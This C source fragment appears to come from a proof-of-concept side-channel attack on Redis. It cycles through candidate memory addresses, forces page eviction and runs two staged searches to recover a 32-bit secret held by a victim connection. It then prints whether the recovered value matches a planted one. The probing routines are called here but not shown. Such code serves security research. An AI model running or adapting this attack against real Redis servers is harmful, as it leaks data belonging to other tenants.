    stage1_result_t s1 = {0};
    stage2_result_t s2 = {0};
    int selected_candidate = -1;

    for (int ci = 0; ci < candidate_count; ci++) {
      ctx.magazine_addr = candidate_list[ci].addr;
      ctx.magazine_baseline_resident = 0;
      ctx.magazine_drop_min = 1;
      magazine_addr = ctx.magazine_addr;

      LOG_PHASE("Candidate %d/%d: magazine=0x%llx final_gain=%d post_gain=%d step_gain=%d final_resident=%d new=%d dist=0x%llx\n",
                ci + 1, candidate_count,
                (unsigned long long)candidate_list[ci].addr,
                candidate_list[ci].final_gain,
                candidate_list[ci].post_gain,
                candidate_list[ci].step_gain,
                candidate_list[ci].final_resident,
                candidate_list[ci].is_new_region,
                (unsigned long long)candidate_list[ci].trigger_distance);
      LOG_PHASE("Waiting for probe magazine to evict to <= %d resident...\n", pre_evict_target);
      uint64_t pre_evict_start = now_ns();
      int pre_evict_rc = warm_and_wait_magazine(c, pid, &ctx, candidate_pre_evict_timeout_s,
                                                pre_evict_target, pre_evict_desired,
                                                pre_evict_stable_polls);
      {
        double pre_evict_s = elapsed_since_s(pre_evict_start);
        timings.pre_evict_s += pre_evict_s;
        LOG_INFO("pre-evict done in %.2fs (total %.2fs)\n",
                 pre_evict_s, timings.pre_evict_s);
      }
      if (pre_evict_rc < 0) {
        LOG_WARN("candidate 0x%llx pre-eviction failed within %ds\n",
                 (unsigned long long)ctx.magazine_addr, candidate_pre_evict_timeout_s);
        continue;
      }
      LOG_INFO("magazine baseline resident = %d pages\n", ctx.magazine_baseline_resident);
      LOG_INFO("magazine drop threshold = %d pages\n", ctx.magazine_drop_min);

      calibration_t candidate_cal = {0};
      if (stage1_calibration_probe(&ctx, &candidate_cal) < 0) {
        LOG_WARN("candidate 0x%llx calibration failed\n",
                 (unsigned long long)ctx.magazine_addr);
        continue;
      }
      LOG_INFO("candidate 0x%llx calibration hi=%d match=%d nomatch=%d\n",
               (unsigned long long)ctx.magazine_addr,
               candidate_cal.hi,
               candidate_cal.match_delta,
               candidate_cal.nomatch_delta);

      int stage1_ok = 0;
      for (int s1_try = 0; s1_try < stage1_attempts; s1_try++) {
        if (s1_try == 0) LOG_PHASE("Running Stage 1...\n");
        else LOG_PHASE("Retrying Stage 1 (%d/%d)...\n", s1_try + 1, stage1_attempts);
        memset(&s1, 0, sizeof(s1));
        uint64_t stage1_start = now_ns();
        int stage1_rc = run_stage1(&ctx, stage1_retries, stage1_margin, scan_lo, scan_hi, &s1);
        {
          double stage1_wall_s = elapsed_since_s(stage1_start);
          double stage1_cal_s = 0.0;
          double stage1_search_s = 0.0;
          split_stage_timing(stage1_wall_s, &s1.stats, &stage1_cal_s, &stage1_search_s);
          timings.stage1_calibration_s += stage1_cal_s;
          timings.stage1_search_s += stage1_search_s;
          LOG_INFO("Stage 1 timing attempt=%d calibration=%.2fs search=%.2fs total=%.2fs cumulative_cal=%.2fs cumulative_search=%.2fs\n",
                   s1_try + 1,
                   stage1_cal_s,
                   stage1_search_s,
                   stage1_wall_s,
                   timings.stage1_calibration_s,
                   timings.stage1_search_s);
        }
        if (stage1_rc == 0 && s1.found) {
          stage1_ok = 1;
          break;
        }
      }
      if (!stage1_ok) {
        LOG_WARN("Stage 1 failed on candidate 0x%llx\n",
                 (unsigned long long)ctx.magazine_addr);
        continue;
      }
      LOG_INFO("Stage 1: upper=0x%08x bit9=%d in %.2fs\n",
               s1.recovered_upper, s1.recovered_bit9, s1.stats.elapsed_s);

      int stage2_ok = 0;
      for (int s2_try = 0; s2_try < stage2_attempts; s2_try++) {
        if (s2_try == 0) LOG_PHASE("Running Stage 2...\n");
        else LOG_PHASE("Retrying Stage 2 (%d/%d)...\n", s2_try + 1, stage2_attempts);
        memset(&s2, 0, sizeof(s2));
        uint64_t stage2_start = now_ns();
        int stage2_rc = run_stage2(&ctx, stage2_retries, stage2_margin,
                                   s1.recovered_upper, s1.recovered_bit9,
                                   &candidate_cal, &s2);
        {
          double stage2_wall_s = elapsed_since_s(stage2_start);
          double stage2_cal_s = 0.0;
          double stage2_search_s = 0.0;
          split_stage_timing(stage2_wall_s, &s2.stats, &stage2_cal_s, &stage2_search_s);
          timings.stage2_calibration_s += stage2_cal_s;
          timings.stage2_search_s += stage2_search_s;
          LOG_INFO("Stage 2 timing attempt=%d calibration=%.2fs search=%.2fs total=%.2fs cumulative_cal=%.2fs cumulative_search=%.2fs\n",
                   s2_try + 1,
                   stage2_cal_s,
                   stage2_search_s,
                   stage2_wall_s,
                   timings.stage2_calibration_s,
                   timings.stage2_search_s);
        }
        if (stage2_rc == 0 && s2.found) {
          stage2_ok = 1;
          break;
        }
      }
      if (!stage2_ok) {
        LOG_WARN("Stage 2 failed on candidate 0x%llx\n",
                 (unsigned long long)ctx.magazine_addr);
        continue;
      }
      LOG_INFO("Stage 2: recovered=0x%08x in %.2fs\n",
               s2.recovered_word, s2.stats.elapsed_s);

      selected_candidate = ci;
      probe_magazine = ctx.magazine_addr;
      break;
    }

    if (selected_candidate < 0) {
      LOG_ERROR("all %d candidates failed\n", candidate_count);
      teardown_pressure(&pressure);
      if (layout_attempt + 1 < layout_attempts) {
        LOG_WARN("retrying full layout attempt with a fresh namespace\n");
        continue;
      }
      redisFree(c);
      redisFree(c_vic);
      return 3;
    }

    LOG_INFO("selected candidate rank=%d magazine=0x%llx\n",
             selected_candidate,
             (unsigned long long)probe_magazine);
    log_phase_timing_summary(&timings);
    printf("\n===== RESULT =====\n");
    printf("planted    secret = 0x%08x\n", secret);
    printf("recovered  word   = 0x%08x\n", s2.recovered_word);
    printf("match: %s\n", (s2.recovered_word == secret) ? "YES [OK]" : "NO [X]");

    teardown_pressure(&pressure);
    redisFree(c);
    redisFree(c_vic);
    return (s2.recovered_word == secret) ? 0 : 5;
  }
  }

  redisFree(c);
  redisFree(c_vic);
  return 3;
}
